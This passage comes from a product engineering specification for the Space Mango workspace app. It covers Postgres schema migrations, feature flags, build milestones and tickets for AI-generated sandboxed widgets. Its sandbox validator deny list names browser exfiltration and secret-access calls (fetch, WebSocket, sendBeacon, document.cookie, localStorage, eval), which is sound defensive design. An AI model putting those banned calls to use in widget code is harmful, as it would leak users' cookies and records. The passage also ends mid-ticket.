   - Columns: `(poll_id text NOT NULL REFERENCES public.space_polls(id) ON DELETE CASCADE, user_id uuid NOT NULL, option_id text NOT NULL, created_at timestamptz NOT NULL DEFAULT now(), PRIMARY KEY (poll_id, user_id, option_id))`.
   - RLS: Space members SELECT (server projection strips `user_id` lists whenever `space_polls.anonymous = true`); authenticated voters INSERT/DELETE only their own vote rows while poll `status = 'open'`.
6. **Versioned Tier-B Widget Storage**:
   - Tier-B `custom-widget` HTML bundles (`<= 98,304` bytes) and `boundEntityIds` live directly inside versioned `space_revisions.document_json` so Draft → Publish → Rollback → Remix version custom widgets atomically with zero separate widget-blob table overhead.
7. **Four Tier-B Sandbox Security Guarantees**:
   - **Zero Network Exfiltration**: `connect-src 'none'` CSP + static validator banning `fetch`, `XMLHttpRequest`, `WebSocket`, `EventSource`, `sendBeacon`, external `<script src>`, and `<iframe`.
- **Opaque Origin Zero-Storage Isolation**: `sandbox="allow-scripts"` omits `allow-same-origin` so the iframe receives a unique opaque origin with no access to Space Mango cookies, `localStorage`, `sessionStorage`, or `indexedDB`.
   - **Scoped `boundEntityIds` + Live RBAC/RLS Ceiling**: Every `MessageChannel` RPC checks `entityId ∈ block.props.boundEntityIds` and routes writes through `/api/v3/spaces/:spaceId/entities/:entityId/records`, enforcing Postgres RLS and `<1ms` Approval AST.
   - **Read-Only Public Share & Zero-Data Remix**: Public `/s/:token` routes clamp widget `capabilities` to `['read']` (`write`/`request_action` refused); `"Make it yours"` clones the sanitized `custom-widget` definition with `0` private records.

### 6.5 V5.0 Schema Drift Reconciliation (`PK-00`) & V5.1 Petri Kernel Tables (`PK-01`) `[IMPLEMENTED]`

Both `src/db/schema.ts` (Drizzle ORM for Cloud SQL PostgreSQL) and `supabase/migrations/` now reconcile cleanly to **51 live `public` tables** with **100% Row-Level Security (RLS)** coverage:

1. **`PK-00` Drift Reconciliation & Dead-Table Cleanup (`supabase/migrations/202612020000_v50_reconcile_drift_and_drop_dead_tables.sql`)**:
   - **Drops 3 dead tables**: `public.connector_credentials`, `workspace_private.google_connector_tokens`, `workspace_private.google_oauth_states` (`DROP TABLE IF EXISTS ... CASCADE`).
   - **Reconciles 20 active runtime tables** from `src/db/schema.ts` with idempotent `IF NOT EXISTS` DDL + RLS policies (`26 - 1 + 20 = 45` `public` tables):
     - **Identity (1)**: `public.users` (`uid`, `actor_uuid`, email/profile).
     - **V4.2 Space Runtime (10)**: `space_record_links`, `space_record_attachments`, `space_calendar_rules`, `space_reminders`, `space_record_comments`, `space_review_schedules`, `space_review_history`, `space_time_sessions`, `space_runtime_artifacts`, `space_runtime_runs`.
     - **V5 Nebula Core (9)**: `nebula_requests`, `nebula_jobs`, `nebula_request_events`, `nebula_context_grants`, `nebula_derived_context`, `nebula_confirmations`, `nebula_routines`, `nebula_routine_runs`, `nebula_usage_ledger`.
2. **`PK-01` Petri Kernel & Paid Enterprise Spine (`supabase/migrations/202612020001_v51_petri_kernel.sql`)**:
   - **Creates 6 new `public` tables (`45 + 6 = 51` live `public` tables)** with 100% RLS + conditional `service_role` grants:
     - `public.space_blocks`: `(space_id, block_id)` composite PK, `card_id`, `type`, `props_json`, `data_ref_json` (`ArtifactPointer`), `version >= 1` CAS, `tombstone`, `provenance_json`, Card-scoped RLS (`private.can_access_card`).
     - `public.petri_transitions`: `transition_id` PK, `run_id` → `nebula_requests`, `lane IN ('interactive', 'build', 'compute_paid', 'ontology_paid')`, `status IN ('pending', 'claimed', 'done', 'failed', 'timeout', 'cancelled')`, `lease_owner`, `lease_generation`, `CHECK (octet_length(input_token_json::text) <= 16384)` & `output_token_json` `<= 16384` byte checks, partial claim (`WHERE status = 'pending'`) & sweep (`WHERE status IN ('pending', 'claimed')`) indexes, and unique `petri_transitions_join_commit_uidx`.
     - `public.space_event_log`: `event_seq bigserial` PK, `(space_id, event_seq)` index, and `AFTER INSERT` trigger `trg_space_event_log_notify` → `public.notify_space_event()` emitting `pg_notify('space_events', json_build_object('spaceId', NEW.space_id, 'eventSeq', NEW.event_seq)::text)`.
     - `public.asset_catalog`: `asset_id uuid` PK, `canonical_name`, `competing_group_key`, `definition_json`, `definition_hash`, `provider_source IN ('catalog', 'nvidia_auto_ontology')`, `rebac_scope_json`.
     - `public.board_lineage`: `lineage_id uuid` PK, unique `(space_id, block_id, asset_id)`, `transform_ref`.
     - `public.tenant_entitlements`: `tenant_id` PK, `plan_tier IN ('free', 'pro', 'enterprise')`, `features_json` (`{"core_spaces":true,"serverless_notebooks":false,"nvidia_auto_ontology":false}`), `monthly_compute_budget_microcents`.
   - **Extends `public.nebula_usage_ledger`**: Adds `compute_cpu_ms`, `compute_mem_mb_sec`, `gpu_ms`, and `artifact_uri` for Stage 2/3 compute and GPU metering.

### 6.6 V5.3 Lite Ontology & Migration Tracking Tables (`202612030001_v53_lite_ontology.sql`) `[IMPLEMENTED]`

`supabase/migrations/202612030001_v53_lite_ontology.sql` (mirrored in `src/db/schema.ts`, totaling **53 `public` tables** with 100% RLS + `public.schema_migrations` checksum registry):

- **Extends `public.asset_catalog`**: Adds `certification_status` (`draft | validated | certified`), `synonyms_json`, and `profile_json` (`ColumnProfile`).
- **`public.ontology_links`**: Cross-Space join graph (`link_id` PK, `tenant_id`, `from_space_id`/`from_entity_id`/`from_field_id`, `to_space_id`/`to_entity_id`/`to_field_id`, `relation_name`, `confidence`, `certification_status`), RLS requiring tenant ownership or membership on both endpoint Spaces (`owner`/`editor` for writes).
- **`public.ontology_actions`**: Declarative concept-to-action bindings (`action_id` PK, `tenant_id`, `space_id`, `target_concept`, `action_key`, `spec_action_id`, `requires_confirmation`), Space-member RLS.
- **`public.schema_migrations`**: Production migration checksum registry (`version` PK, `filename`, `sha256`, `applied_at`) with `service_role`-only RLS, managed under `pg_advisory_lock(84729104)` by `scripts/migrate-production.mjs`.

---

## 7. Experimentation, Feature Flags & Clean Rebuild Execution Plan

### 7.1 Historical V3 Clean 3-Phase Build Plan *(Completed — Superseded by V4.0 §7.3 & V4.1 §7.5)*

#### Phase 1 — Core Platform, Live Supabase Postgres Store, Non-Blocking Nebula & Async Sub-Agents
1. **Lean Clean-Build DB Migration (`supabase/migrations/202611250002_v3_lean_clean_build.sql`)**: Apply `space_docs`, `memory_edges`, `memory_episodes` bi-temporal + HNSW + `search_tsv`, `space_records` `jsonb_path_ops` + `FILLFACTOR=80` + `tenant_id`, `minimized_card_ids`, `parent_message_id`, and Sub-Agent job columns.
2. **Core Schema Upgrade (`src/v3/`)**: Upgrade `SpaceDocument / AppSpec v3.5` with Living Doc (`docs`, `docId`), `minimizedTile`, optional `companion`, `AppSpecDiff` (`v1 → v2` additive applier), and shared schemas + unit tests.
3. **Real Supabase Postgres Store (`modules/v3/postgres-store.js`)**: Persist all `/api/v3/*` Spaces, Living Docs, Records, Jobs, Drafts, Share Links, Reactions, Temporal Memory, and Nebula Threads in Supabase Postgres 17 via Supavisor `:6543` (keeping in-memory store for fast unit tests behind the exact same interface).
4. **Non-Blocking Nebula Orchestrator + Async Sub-Agents + `@ai-sdk/code-mode` (`modules/v3/nebula-orchestrator.js`, `subagent-runtime.js`, `builder.js`, `codemode.js`, `memory.js`)**:
   - Single SDK: Vercel AI SDK (`ai` + `@openrouter/ai-sdk-provider` + `@ai-sdk/code-mode`).
   - Nebula clarifies warmly and dispatches async Builder (`constellation.svg`), QuickJS Code Mode Analyst (`spiral-galaxy.svg`), Context Switcher, Connector Sub-Agent, and Temporal Memory Curator (`<50ms` handoff, immutable `ContextSnapshot`, `baseRevisionNumber` conflict check, cancellation, zero hardcoded categories).
   - Full E2E contract & concurrency tests passing 100%.

#### Phase 2 — Clean React 19 UI (In-House `NebulaMessageBlocks` + `BlockRenderer` + Tiptap Living Docs + 3-Tier Icons)
5. **Default Entry & 3-Tier Icons**:
   - Make V3 `SpaceDesk` default post-login entry (`App.tsx`, `?v2=1` legacy opt-in).
   - Stage `/brand/space-mango-orbit.png`, all **22 celestial icons** (`/assets/agent-icons/*.svg`), and all **100 app icons** (`/assets/app-icons/*.svg`).
6. **Build In-House `NebulaMessageBlocks` + `BlockRenderer` + `@tiptap/react`**:
   - Nebula built on custom `NebulaMessageBlocks` + Vercel AI SDK streaming (streaming turns, message reactions, threaded `→ N replies`, live celestial Sub-Agent pills with Cancel/Open).
   - Space Mango Block + Tiptap Library: **Minimized Living Tiles** (Ref 1), **Calm Expanded Cards** (`... | [ ] | ×`, tabs with live counts, direct `+ Add` data entry & encouraging empty states — Ref 2), **Tiptap Living Doc Card** with slash commands & live embeds, **Companion Celebration Block** (`Cheer` / `Dance` / `High five` — Ref 3), TanStack Table, Recharts, and **3-Level Nested CSS Tokens**.

#### Phase 3 — Supabase Realtime Collaboration, Share/Remix Polish & Live Acceptance
7. **Wire Supabase Realtime Private Channels**: Live Sub-Agent completion tiles (`user:{id}:jobs`), live multi-user record/doc updates, emoji Cheers, presence avatars, and opt-in **View together** (`binary-planets.svg`).
8. **Full Live E2E & Cross-Tenant RLS Acceptance**: Verify 2-user Share (`/s/:token`) → **"Make it yours"** Remix → Draft → Publish → Approval Inbox → Living Doc co-edit → Temporal Memory recall/supersession on live Vercel + Supabase.

### 7.2 Feature Flags
| Flag | Type | Default | Description |
|---|---|---|---|
| `SPACE_MANGO_V3_DEFAULT` | `boolean` | `true` | Routes authenticated users directly to V3 `SpaceDesk` (`?v2=1` opts into legacy). |
| `ENABLE_ASYNC_SUBAGENT_BUILDS` | `boolean` | `true` | Nebula dispatches Space/Card builds asynchronously so Chat never blocks. |
| `DESK_MAX_OPEN_CARDS` | `number` | `3` | Max expanded Cards side-by-side on Desktop (others stay accessible as Minimized Living Tiles). |
| `TEAM_DRAFT_PREVIEW_REQUIRED` | `boolean` | `true` | Stages `AppSpecDiff` edits as preview draft when Space has active teammates. |
| `ENABLE_SOCIAL_REMIX` | `boolean` | `true` | Enables 1-click `"Make it yours"` cloning on shared links. |
| `ENABLE_CODEMODE_ANALYST` | `boolean` | `true` | Enables hidden `@ai-sdk/code-mode` QuickJS sandbox for multi-entity reports & connector joins. |
| `ENABLE_SUPABASE_REALTIME` | `boolean` | `true` | Enables Supabase Realtime Private Channels for live jobs, record/doc sync, reactions, and View together. |
| `ENABLE_ASYNC_GRAPHITI` | `boolean` | `false` | Dormant optional flag for future enterprise 3+ hop Graphiti outbox (Temporal Hybrid Postgres handles all R1/R2 memory). |
| `ENABLE_V4_TOOL_CALLING_NEBULA` `[IMPLEMENTED]` | `boolean` | `true` | Enables 20-turn `messages[]` + 11 Zod tools + typed `blocks_json` action/question/build cards in Nebula. |
| `ENABLE_V4_CUSTOM_WIDGETS` `[IMPLEMENTED]` | `boolean` | `true` | Enables Tier-B `custom-widget` synthesis (`widget_subagent`) and sandboxed `MessageChannel` execution. |
| `V4_WIDGET_MAX_BYTES` `[IMPLEMENTED]` | `number` | `98304` | Maximum allowed UTF-8 byte size (`96 KiB`) for validated Tier-B `custom-widget` HTML bundles. |
| `ENABLE_V4_CARD_PORTABILITY` `[IMPLEMENTED]` | `boolean` | `true` | Enables cross-Space Move Card, Copy Card (with/without data), and user-scoped Home Desk Pins. |
| `ENABLE_V4_PWA_POPOUT` `[IMPLEMENTED]` | `boolean` | `true` | Enables `/popout/:spaceId/:cardId` standalone card windows and installable PWA manifest/service worker. |
| `V41_WIDGET_IMG_POLICY` `[V4.1 BUILD TARGET]` | `'data-only' \| 'proxy'` | `'data-only'` | Tier-B image policy. `data-only` sets `img-src data: blob:`; `proxy` allows only host-signed `/api/v3/media/:hash` URLs. Never `https:`. |
| `NEBULA_MODEL_CHAIN` `[V4.1 BUILD TARGET]` | `string[]` | `[paid primary, paid fallback, free last-resort]` | Ordered OpenRouter model fallback for Nebula; Builder/Widget have their own chain (`BUILDER_MODEL_CHAIN`). |
| `RATE_LIMIT_NEBULA_PER_MIN` / `RATE_LIMIT_BUILDS_PER_HOUR` `[V4.1 BUILD TARGET]` | `number` | `20` / `30` | Per-user token-bucket limits enforced in the API gateway before any LLM call; exceeded → calm copy (§1.2.1.C). |
| `DAILY_AI_BUDGET_MICROCENTS` `[V4.1 BUILD TARGET]` | `number` | env-defined | Hard per-user daily ceiling read from `ai_usage_ledger`; Day-to-day `$0-LLM` features keep working when exhausted. |
| `ENABLE_PRODUCT_TELEMETRY` `[V4.1 BUILD TARGET]` | `boolean` | `true` | Emits the §7.5.D event taxonomy (no PII, no record values) to `product_events`. |
| `ENABLE_LEGACY_V2_BUNDLE` `[V4.1 BUILD TARGET]` | `boolean` | `false` | When `false`, legacy `TaskWorkspace`/`AppGallery` are excluded from the default route graph (still reachable via `?v2=1` lazy import until removal). |
| `ENABLE_SPACE_AUTOMATIONS` `[V4.2 BUILD TARGET]` | `boolean` | `false` | Enables `$0-LLM` Code Mode saved Space Automations (`V42-05`); stays `false` until `V41-13` fail-closed sandbox & evals pass. |
| `ENABLE_V42_AGENT_POWERS` `[V4.2 BUILD TARGET]` | `boolean` | `false` | Enables declarative `AppSpec.powers[]` (Web Research, Vision Scan, Custom Skills, external MCP/Webhooks — `V42-08`). |
| `ENABLE_V42_APP_AI_PANELS` `[V4.2 BUILD TARGET]` | `boolean` | `false` | Enables in-app `ai-panel` block & multimodal row/image-field review triggers (`AppSpec.aiTasks` v2 — `V42-09`). |
| `PETRI_KERNEL_V1_ENABLED` `[IMPLEMENTED]` | `env string` | enabled (`!== '0'`) | Enables Petri runtime HTTP/SSE endpoints (`GET /api/v3/spaces/:spaceId/stream`, `POST /api/v3/spaces/:spaceId/command` in `router-petri.js`) and `startPetriWorkerLoop` in `apps/fluid-workspace/worker.js`. Set to `'0'` to disable. |
| `ALLOW_LOCAL_PYTHON_SANDBOX` `[IMPLEMENTED]` | `env string` | unset / `'0'` in prod | In `apps/fluid-workspace/modules/v3/runtime-sandbox.js`, when `NODE_ENV === 'production'` and `ALLOW_LOCAL_PYTHON_SANDBOX !== '1'`, local Python execution fails closed with `503 SANDBOX_ISOLATION_REQUIRED`, requiring an isolated `ComputeRunner` (Stage 2 Paid Serverless Agent Notebooks via gVisor + DuckDB/Polars). |
| `PETRI_NOTIFY_CHANNEL` `[IMPLEMENTED]` | `env string` | `'space_events'` | PostgreSQL `LISTEN`/`NOTIFY` channel name used by `notify_space_event()` and `createPgNotifyFanout`. |
| `PETRI_FANOUT_PROVIDER` `[IMPLEMENTED]` | `env string` | `'pg_notify'` | Selects `EventFanoutProvider` mode in `createEventFanout` (`'pg_notify'` single-connection `LISTEN` default, or external sharded adapter). |
| `PETRI_EVENT_RETENTION_MS` `[IMPLEMENTED]` | `env number` | `604800000` (7 days) | Retention window enforced every `60_000ms` by `pruneOldSpaceEvents` in `startPetriWorkerLoop` (`apps/fluid-workspace/worker.js`). |
| `tenant_entitlements.features_json` (`core_spaces`, `serverless_notebooks`, `nvidia_auto_ontology`) `[IMPLEMENTED]` | `jsonb` flags | `core_spaces: true`, others `false` | Per-tenant feature gates checked by `EntitlementGate.checkFeature` (`DefaultEntitlementGate`) across `compute_paid` (Stage 2 Serverless Agent Notebooks) and `ontology_paid` (Stage 3 NVIDIA Auto Ontology) lanes. |

### 7.3 Space Mango V4.0 4-Milestone Execution Plan (Phased Build & Hard Gates) `[IMPLEMENTED]`

| Milestone | Target Scope & Deliverables | Exact Repo Files | Hard Acceptance Gate |
|---|---|---|---|
| **V4-P1: Multi-Turn Tool-Calling Nebula & Action Cards** | Apply `202611250004_v4_hybrid_widgets_and_chat_blocks.sql` (`nebula_messages.blocks_json`, `turn_id`, `status`, `revision`, `client_id`); replace 14-case regex waterfall in `nebula-orchestrator.js` with 20-turn `messages[]` + 11 Zod tools (`nebula-tools.js`); add `POST /api/v3/nebula/decisions` & `/turns/:turnId/stop` in `router.js`; render clickable `action_card`, `question_card`, and live `build_card` + Stop/Retry in `NebulaMessageBlocks.tsx`. | `supabase/migrations/202611250004_*.sql`, `apps/fluid-workspace/modules/v3/{nebula-tools.js,nebula-orchestrator.js,postgres-store.js,store.js,router.js}`, `apps/space-mango-web/src/features/v3-desk/{NebulaMessageBlocks.tsx,api.ts,SpaceDesk.tsx,types.ts}` | Typo prompt (`"make me home renovation all"`) -> `propose_action` / `create_space`; follow-up `"yes"` OR button click creates the right Space without conflating open Space; Stop/Retry leaves zero duplicate turns. |
| **V4-P2: Tier-A Rich Blocks, 12+ Field Types, Polls & Layout Preservation** | Expand `src/v3/space-document.ts` with `SpaceFieldTypeV4` + 19 Tier-A blocks (`calendar`, `gallery`, `timeline`, `progress-bar`, `quick-log`, `streak-badge`, `filter-bar`, `poll`); update `builder.js` so `normalizeSynthesizedDocument` preserves LLM layouts instead of forcing `enrichEntityWorkspace`; implement `modules/v3/poll-service.js` + poll endpoints; implement 8 new blocks + `RowDetailDrawer.tsx` in frontend. | `src/v3/space-document.ts`, `apps/fluid-workspace/modules/v3/{builder.js,poll-service.js,router.js,postgres-store.js,store.js}`, `apps/space-mango-web/src/features/v3-desk/{BlockRenderer.tsx,RowDetailDrawer.tsx,v3-desk.css,types.ts}` | Root `npm test` verifies all 19 blocks + 12+ fields + layout preservation; Poll create/vote/anonymous/close E2E passes; `RowDetailDrawer` edits `textarea`/`tags`/`rating`/`image` cleanly on mobile & desktop. |
| **V4-P3: Tier-B Sandboxed Custom Widget Engine & `MessageChannel` Bridge** | Add `widget_subagent` in `subagent-runtime.js`; implement `modules/v3/widget-synthesizer.js` with strict `<= 96 KiB` static security validator; add `POST .../cards/:cardId/widget-action` in `router.js`; implement `widget-bridge.ts` (`window.__spaceMango` + `VEIL_CSS` + `ResizeObserver`) and `CustomWidgetFrame.tsx` (`sandbox="allow-scripts"`, CSP `connect-src 'none'`, host `requestAction` modal, Supabase Realtime push into open widgets). | `apps/fluid-workspace/modules/v3/{widget-synthesizer.js,subagent-runtime.js,router.js}`, `apps/space-mango-web/src/features/v3-desk/{widget-bridge.ts,CustomWidgetFrame.tsx,BlockRenderer.tsx}` | Static security test rejects `fetch`/`WebSocket`/`localStorage`/`eval`/`<script src>`; browser test confirms widget reads/writes real `space_records` via `MessageChannel`, triggers `requestAction` approval, and syncs live across 2 tabs. |
| **V4-P4: Card Portability, Home Pins, Pop-Out Windows & PWA** | Implement `modules/v3/card-portability.js` (`moveCard`, `copyCard` with entity/field/query ID remapping, `home_pins` CRUD & reorder); add `HomePinsTray.tsx` + Move/Copy/Pin controls inside Calm Card `...` menu; add standalone `/popout/:spaceId/:cardId` route (`PopoutCardPage.tsx`) + `vercel.json` rewrite; add installable PWA `manifest.webmanifest` & `sw.js`. | `apps/fluid-workspace/modules/v3/{card-portability.js,router.js,postgres-store.js,store.js}`, `apps/space-mango-web/{public/manifest.webmanifest,public/sw.js,src/features/v3-desk/HomePinsTray.tsx,src/features/v3-desk/PopoutCardPage.tsx}`, `vercel.json` | E2E verifies Move & Copy (`includeData: true/false`) preserve RLS/ACLs cleanly; Home Pins reorder persists in Supabase; `/popout/:spaceId/:cardId` & PWA install pass live browser QA with 0 HTTP `>= 400` errors. |

### 7.4 Space Mango V4.0 Detailed PM Engineering Tickets (Dev Cycle Backlog)

> **Execution Governance:** Wave-based execution ensures zero file merge collisions. Coding subagents may edit **only** the exact files owned by their assigned tickets; `MASTER_DOCUMENTATION.md` is updated exclusively by the PM/Coordinator.

| Ticket ID | Wave | Title & Detailed Engineering Scope | Owner Role | Owned File Paths | Acceptance Criteria (Hard Gate) | Status |
|---|---|---|---|---|---|---|
| **`V4-01`** | **W1** | **Core Schema `AppSpec v4.0` (13 Field Types, 19 Tier-A Blocks, Tier-B `custom-widget` & Diff Ops)**: Extend `SpaceDocumentV3`/`v4.0` to allow `version: '3.1' \| '3.5' \| '3.6' \| '4.0'`, 13 `SpaceFieldType` values (`string`, `textarea`, `number`, `currency`, `rating`, `progress`, `boolean`, `date`, `datetime`, `email`, `url`, `tags`, `image`) + metadata (`currencyCode`, `maxRating`, `step`, `placeholder`), 8 new `BlockType` values (`calendar`, `gallery`, `timeline`, `progress-bar`, `quick-log`, `streak-badge`, `filter-bar`, `poll`) + `custom-widget` (`CustomWidgetBlockSpec`), additive V4 `AppSpecDiffOp`s (`upsert_custom_widget`, `remove_block`, `reorder_cards`), validation (`boundEntityIds`, `<= 98,304` byte check, view validation), and clean remix preservation (keep custom widget schema, strip private records). | `V4 Core Schema & Migration Dev` | `src/v3/space-document.ts`, `tests/v3-space-document.test.js` | `npm run build` compiles TS cleanly; `npm test` passes 100% including new tests covering all 13 fields, 19+1 blocks, V4 diff ops, and remix sanitization. | `DONE` |
| **`V4-02`** | **W1** | **Non-Destructive Supabase Postgres 17 V4 Migration (`20 → 23` Tables)**: Author additive DDL migration expanding `nebula_messages` (`blocks_json`, `turn_id`, `status`, `revision`, `client_id` + unique partial idempotency index `(thread_id, client_id) WHERE client_id IS NOT NULL`), extending `v3_subagent_jobs` (`thread_id`, `message_id`), and creating `home_pins`, `space_polls`, and `space_poll_votes` with `ENABLE ROW LEVEL SECURITY`, owner/member policies using `(SELECT auth.uid())` and `private.is_space_member(space_id)`, and composite indexes. Zero `DROP TABLE` / `DROP POLICY`. | `V4 Core Schema & Migration Dev` | `supabase/migrations/202611250004_v4_hybrid_widgets_and_chat_blocks.sql` | SQL parses cleanly, uses purely additive `IF NOT EXISTS` DDL, and applies cleanly on live Supabase project `hnhjvqawapvethogmndl`. | `DONE` |
| **`V4-03`** | **W1** | **Tier-B Custom Widget Synthesizer & Static Security Validator**: Implement standalone `widget-synthesizer.js` exposing `validateCustomWidgetHtml(html, { maxBytes = 98304 })` (rejecting `> 98,304` UTF-8 bytes and banning `fetch`, `XMLHttpRequest`, `WebSocket`, `EventSource`, `navigator.sendBeacon`, `window.open`, `document.cookie`, `localStorage`, `sessionStorage`, `indexedDB`, `eval`, `new Function`, `<script src`, `<link rel`, `<iframe`, `<object`, `<embed`, `javascript:` URIs) and `synthesizeCustomWidget({ prompt, title, entities, theme })` (calling OpenRouter when configured with `AbortSignal`, validated through `validateCustomWidgetHtml`, with a clean interactive deterministic fallback bound to `window.__spaceMango`). | `V4 Widgets, Polls & Portability Dev` | `apps/fluid-workspace/modules/v3/widget-synthesizer.js` | Pure extractable module (`<=96 KiB` validator catches 100% of forbidden patterns; synthesized output calls `window.__spaceMango.ready()` and `listRecords`/`createRecord`). | `DONE` |
| **`V4-04`** | **W1** | **Multi-User Space Polls Domain Service**: Implement `$0-LLM` `poll-service.js` exposing `createPoll`, `listPolls`, `getPoll`, `votePoll`, and `closePoll` over injected `store` (`2..10` bounded option labels, `allowMultiple`, `anonymous`, atomic vote toggle/replacement, closed-poll guard `POLL_CLOSED`, and strict voter-ID stripping when `anonymous: true`). Enforce Space membership (`use` / `shape` for close). | `V4 Widgets, Polls & Portability Dev` | `apps/fluid-workspace/modules/v3/poll-service.js` | Cleanly handles single/multi-choice votes, vote retraction/change, `anonymous` identity redaction, and closed poll rejections. | `DONE` |
| **`V4-05`** | **W1** | **Cross-Space Card Portability & Home Pins Service**: Implement `card-portability.js` exposing `moveCard(store, actor, { sourceSpaceId, cardId, targetSpaceId, targetIndex })`, `copyCard(store, actor, { sourceSpaceId, cardId, targetSpaceId, includeData })` (deep-clones referenced entities, fields, queries, docs, and remaps field/entity/query/doc IDs cleanly across blocks and optionally clones rows via `createRecord`), and `homePins` helpers (`listHomePins`, `pinCardToHome`, `unpinHomeCard`, `reorderHomePins`). Enforces `owner`/`editor` (`shape`) ACL on move and target Space. | `V4 Widgets, Polls & Portability Dev` | `apps/fluid-workspace/modules/v3/card-portability.js` | Moving/copying cards preserves all bindings (`entityId`, `queryId`, `docId`, `custom-widget.boundEntityIds`) without mutating source data on `includeData: false`; Home Pins isolate strictly per `actor`. | `DONE` |
| **`V4-06`** | **W1** | **Nebula 11-Tool Registry & Atomic Decision Executor (`nebula-tools.js`)**: Define all `11` Zod v4 Vercel AI SDK `ai@^7.0.181` tools (`create_space`, `evolve_space`, `create_custom_widget`, `upsert_records`, `query_records`, `edit_living_doc`, `create_poll`, `propose_action`, `ask_clarification`, `manage_desk`, `manage_jobs`) using AI SDK v7 `tool({ description, inputSchema, execute })` API, plus `executePendingDecision({ store, actor, threadId, messageId, toolUseId, confirmationToken, outcome, choiceId })` (1-time atomic execution preventing double-confirm) and deterministic multi-turn heuristic fallback (recognizes typo requests like `"make me home renovation all"`, separates create-new-Space from open-Space context, and resolves `"yes"`/`"go ahead"` against prior pending confirmation/question blocks). | `V4 Nebula Tools & Builder Dev` | `apps/fluid-workspace/modules/v3/nebula-tools.js` | Zero AI SDK v7 schema errors; offline fallback + live tool calls both resolve multi-turn typos and `"yes"` confirmations cleanly and never confuse open Space with new Space requests. | `DONE` |
| **`V4-07`** | **W1** | **Builder V4.0 Layout Preservation & Rich Multi-Block Synthesis**: Upgrade `builder.js` so `normalizeSynthesizedDocument` repairs missing IDs/permissions/queries, strips `seedRecords`, and **preserves 100% of valid LLM-composed multi-card/multi-view `blocks[]`** (`calendar`, `gallery`, `timeline`, `progress-bar`, `quick-log`, `streak-badge`, `filter-bar`, `poll`, `custom-widget`, etc.)—running `enrichEntityWorkspace` ONLY as a fallback when a card has 0 valid views/blocks. Update `synthesizeSpaceDocument` & `synthesizeAppSpecDiff` prompts for V4 13 field types + 19 Tier-A blocks (`upsert_custom_widget`, `remove_block`, `reorder_cards` ops supported). | `V4 Nebula Tools & Builder Dev` | `apps/fluid-workspace/modules/v3/builder.js` | Custom LLM views containing `calendar`, `gallery`, `timeline`, `progress-bar`, etc. survive `normalizeSynthesizedDocument` intact without being overwritten by one fixed template. | `DONE` |
| **`V4-08`** | **W2** | **Dual Store V4 Parity (`store.js` + `postgres-store.js`)**: Update BOTH in-memory and Supabase Postgres stores with identical async contracts: (1) `normalizeRecordValues` supporting all 13 field types (`currency`, `rating`, `progress`, `textarea`, `tags` array, `datetime`, `email`, `url`, `image`); (2) `appendTurn` / `updateMessageBlocks` / `getThreadMessages` persisting `blocksJson`, `turnId`, `status`, `revision`, `clientId` (idempotent return on duplicate `(thread_id, client_id)`); (3) `saveDraft`/`updateSpaceDocumentDirect` for move/copy/reorder; (4) `createSubAgentJob`/`updateSubAgentJob` storing `threadId`/`messageId`; (5) `homePins` CRUD/reorder; (6) `space_polls`/`space_poll_votes` CRUD/vote/close using `actor.uuid` for all Postgres `uuid` columns. | `V4 Backend Integration Dev` | `apps/fluid-workspace/modules/v3/store.js`, `apps/fluid-workspace/modules/v3/postgres-store.js` | Exact API parity between `store.js` and `postgres-store.js`; idempotent `clientId` prevents duplicate messages; all V3 tests remain green. | `DONE` |
| **`V4-09`** | **W2** | **Multi-Turn Orchestrator, `widget_subagent` & 9 V4 HTTP Routes**: Rewrite `nebula-orchestrator.js` to hydrate up to `20` turns from `store.getThreadMessages` into Vercel AI SDK `messages[]`, run `streamText({ model, system, messages, tools, stopWhen: stepCountIs(5), abortSignal })` with active-turn `AbortController` map (`stopNebulaTurn`), persist typed `blocks[]` (`text`, `tool_use`, `tool_result`, `action_card`, `question_card`, `build_card`, `poll_card`), and emit BOTH V4 typed frames (`turn_state`, `message_started`, `message_delta`, `message_block`, `message_finished`) AND backward-compatible V3 SSE (`status`, `delta`, `done`). Add `widget_subagent` (`synthesizeCustomWidget` + `upsert_custom_widget` draft/commit) in `subagent-runtime.js`. Wire all 9 new V4 endpoints (`decisions`, `turns/:turnId/stop`, `cards/:cardId/move`, `cards/:cardId/copy`, `home/pins`, `home/pins/:pinId`, `home/pins/order`, `polls`, `polls/:pollId/vote`, `polls/:pollId/close`, `widget-action`) in `router.js`. | `V4 Backend Integration Dev` | `apps/fluid-workspace/modules/v3/nebula-orchestrator.js`, `apps/fluid-workspace/modules/v3/subagent-runtime.js`, `apps/fluid-workspace/modules/v3/router.js` | `npm test` (root) and all `16/16` existing tests in `v3-router.test.js` pass with zero regressions, plus all 9 V4 routes respond per Section 5.7. | `DONE` |
| **`V4-10`** | **W3** | **Chat Block Renderer (`NebulaMessageBlocks.tsx`) & `RowDetailDrawer.tsx`**: Build `NebulaMessageBlocks.tsx` rendering typed `NebulaMessageBlock[]` (`text`, `tool_use` activity pill, `tool_result`, clickable `action_card` with confirmed/cancelled states, `question_card` choice chips, live `build_card` with `constellation.svg`/Open/Cancel/Retry, and interactive `poll_card`) using plain consumer English (zero jargon). Build `RowDetailDrawer.tsx` (opaque accessible `@base-ui/react` / portal drawer) supporting full viewing and editing of all 13 field types (`textarea`, `currency`, star `rating`, `progress` slider, `tags` chips, `image` preview, `url`/`email`, attribution, Save & Delete). | `V4 Frontend Chat & Widget Sandbox Dev` | `apps/space-mango-web/src/features/v3-desk/NebulaMessageBlocks.tsx`, `apps/space-mango-web/src/features/v3-desk/RowDetailDrawer.tsx` | Clean TypeScript components; clickable confirmation & choice cards invoke callbacks with `toolUseId` + `confirmationToken`; Row Detail drawer handles all 13 field types smoothly. | `DONE` |
| **`V4-11`** | **W3** | **Tier-B Sandboxed Widget Bridge (`widget-bridge.ts`) & `CustomWidgetFrame.tsx`**: Implement `widget-bridge.ts` composing strict CSP (`default-src 'none'; script-src 'unsafe-inline'; style-src 'unsafe-inline'; img-src data: https:; font-src data:; connect-src 'none'; form-action 'none'; base-uri 'none'; frame-ancestors 'none'`), transparent `VEIL_CSS`, `window.__spaceMango` boot shim (`ready`, `listRecords`, `createRecord`, `updateRecord`, `deleteRecord`, `runQuery`, `requestAction`, `onRecordsUpdated`, `onThemeChanged`), and `ResizeObserver` height reporter (`120..960px`). Build `CustomWidgetFrame.tsx` mounting `<iframe sandbox="allow-scripts" referrerpolicy="no-referrer" srcdoc={...} />`, connecting via private `MessageChannel`, enforcing `boundEntityIds` & capability ceiling (forcing `['read']` on public `/s/:token`), presenting a calm confirmation dialog on `requestAction`, and forwarding Realtime updates into `port1`. | `V4 Frontend Chat & Widget Sandbox 